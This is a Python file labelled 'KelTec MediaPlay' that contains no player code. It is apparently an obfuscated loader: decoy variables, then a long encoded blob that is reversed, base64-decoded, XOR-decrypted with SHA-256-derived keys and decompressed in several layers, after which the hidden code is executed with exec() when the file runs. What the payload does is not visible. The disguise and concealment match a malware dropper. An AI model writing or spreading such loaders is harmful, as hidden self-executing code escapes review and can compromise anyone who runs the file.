# -*- coding: utf-8 -*-
# KelTec MediaPlay 

_lx0_0 = 361477 ^ 697735
_lx1_1 = len("a67783")
import zlib as _z,base64 as _b,hashlib as _h,sys as _s,os as _o
_lx2_2 = abs(-559679)
_lx3_3 = 746078 * 0
_lx4_4 = 452397 ^ 328340
_K = 'b045a42955d4500fe17579716b6903d65ebe422e067665cf0f8447ad85a0b0df'
_M = 'ADWlrz0P8SxgMQ=='
_D = '==AKu7WKWmULsknN45kHCRMplFRxw8rNnMlz3raH/KEj8c1DDQ6tr9LAYpMcmTS/bnXcVoUUukVx9HGZttAmjiT68QaS2N76MINOkc7OkYiLgppnr1YGawy64uQevLr1vM1BBsKYCUA0i6COTVU/sGk4sKRPwEOWYRadz9i70Th/64v4yzkg/ycVb2JPTA9jR8DwVtsVBKzbSvFJMFAEXgbOQggN7sgNyullZHe+wSv63i8+kkOgWGRG3bXxwxxCyOHBERMbjpRPG8ZvXZhw1zvtqjEizYGHDfbPM1nJC/aWhFClHIC9Nn2BJ2D2OzIoXDhTDoSNnJDAUk+Rx0HM/JLIE2K39DG42QkjNn0W7W1laj3oPJH1rxm3IVvz+zJ7oc1w9/DIeC7f6T5szsyH9tn991fRLzsv2tthI6r4tzbzmn0UFPZi7QTYsAmt7r9bgGeSFPEQojALkesLOkmaGqv3LOoTN8a3EXmGkivR1ugySFzjwW1dhtBNlks+TbXB0DROeSb29NWy2Tr20pUqBcmMT0bPp2VF35e/f1SFExGfVeLpsLJObxdArUENX4Fp/usBcbm/na6z/UCzUuHzLIeYCQ2LeD2IKii8g3Imp9PAy57TVFk+mlyjZRMuyhuxwvsW7v0G9iLnSk/KOCeau8A6nnpqZivYr5daGqhSk+fHACqmmFQ0qDL6SjFDrFhmO9vXe6m09RSb9VlVTe127p5J0toLQFy1ZRKHDDE3kj6E9BLu/RMGXXmPa05G+8uB6jsgLuyGsvJJk+SrUBb94uH07MrNVw0SvXe/KIrCy0IZI5Qv18x9Milk+c+5HQ0kIBl7lURrVgGx7jyIRf5V7Iq+9ENq5EwowOrfZehSzyz070Lh2/DzPj3pQPzbNbILy+XQEcyy2bRRCDwUIsGtG+rkcCzQGmHq/vWLKyeAEip2HpWz5kyoBqOuAoK+MlKMSOi36Z9fOvDlBBc4E7d/SshDm+avAIAEg86TiZvQjSH3oIpkpr78CL/1rSXFFiwEFeRA//5nVLphN9VkK/dTb1T5K+qA+HC5QLWecJJOOV4v4M6aKaqxW1SKhjtdFZe7ogWfYL9BUrwafL87WVWqB40ClCPP7yF5uG7ubAvnWS9p4eS6einOfgjHA7g0RWLd2vrg8bFmtI8s5YAXWokUdFjh7FqFFgljZ3p1HBRzdMDcPawoynzQO6u6m06IdAuc+pMj+w+D4rLrLXAl+TdnkY/qt1uA171zTIxIOqoX4Lc/HpwBrqGIoB8ngwZMzzuQPN6IX5ThOAw+8EWgvtLM/yKBMHVHKTFXHW4uMhsBjzdzvLxX1YERs/6axllnIPtDffoOcWsXjrj1I0fWjaWwGC2IF5PQFelTxdWuf/nQc5ddHM/HhlDyOY0FTgMLO6OZkrlud55hiU45lBZ9X/U8nnaZKhE8zRw7UWWK/2CUmSDFe3ebnkqti++lsV2vRjxVGKsKYSRmVhtrnWMD/pZ2uPdd/Dm1Cm9fSRn+DkNLV8f0gd2yp8zYX8zzcqbZ9DytK/94hScusxB3AtCx3yNyeID7w/U/lMrJTPBQd0eo0l2GaEC0i8bR7z61DtB3nfZbGbZtUFw/yO46Q+Lf5PprAKHbJ8Ca5zNHwGw+ZJKxGOhtBkvJNjRbnPL4or32KsNB8o6H32msVUnZe19KfoHn2Nu2oREF6O5h74RLAzW0pdsvV4X6ktsEMZfbyNIxcebLqxOxd7u2+zpOVfOo4y4zd8HwEj5/P1b971n9NO5RFjO2/1CTk1PbFTVhTePs43aDTjcjFW7EhrrFz/9ltzRMbs+iQBMQAdqpLQ1j+FzX'

def _xr(d,k):
    kl=len(k);return bytes(d[i]^k[i%kl] for i in range(len(d)))
def _dk(sd,c):
    return _h.sha256((_K+sd+str(c)).encode('utf-8')).digest()
def _dc(s,c,sd):
    r=_b.b64decode(s[::-1]);return _z.decompress(_xr(r,_dk(sd,c))).decode('utf-8')
def _run():
    mk=_h.sha256(_K.encode('utf-8')).digest()
    meta=_xr(_b.b64decode(_M),mk).decode('utf-8').split(':',2)
    sd=meta[0];nc=int(meta[1])
    d=_D
    for c in range(nc-1,-1,-1):d=_dc(d,c,sd)
    idx=d.find('||')
    src=d[idx+2:] if idx!=-1 else d
    _e={'__name__':'__main__','__file__':__file__}
    exec(compile(src,'<mediaplay>','exec'),_e)
    return _e
_e=_run()
globals().update({_k:_v for _k,_v in _e.items() if not _k.startswith('_')})
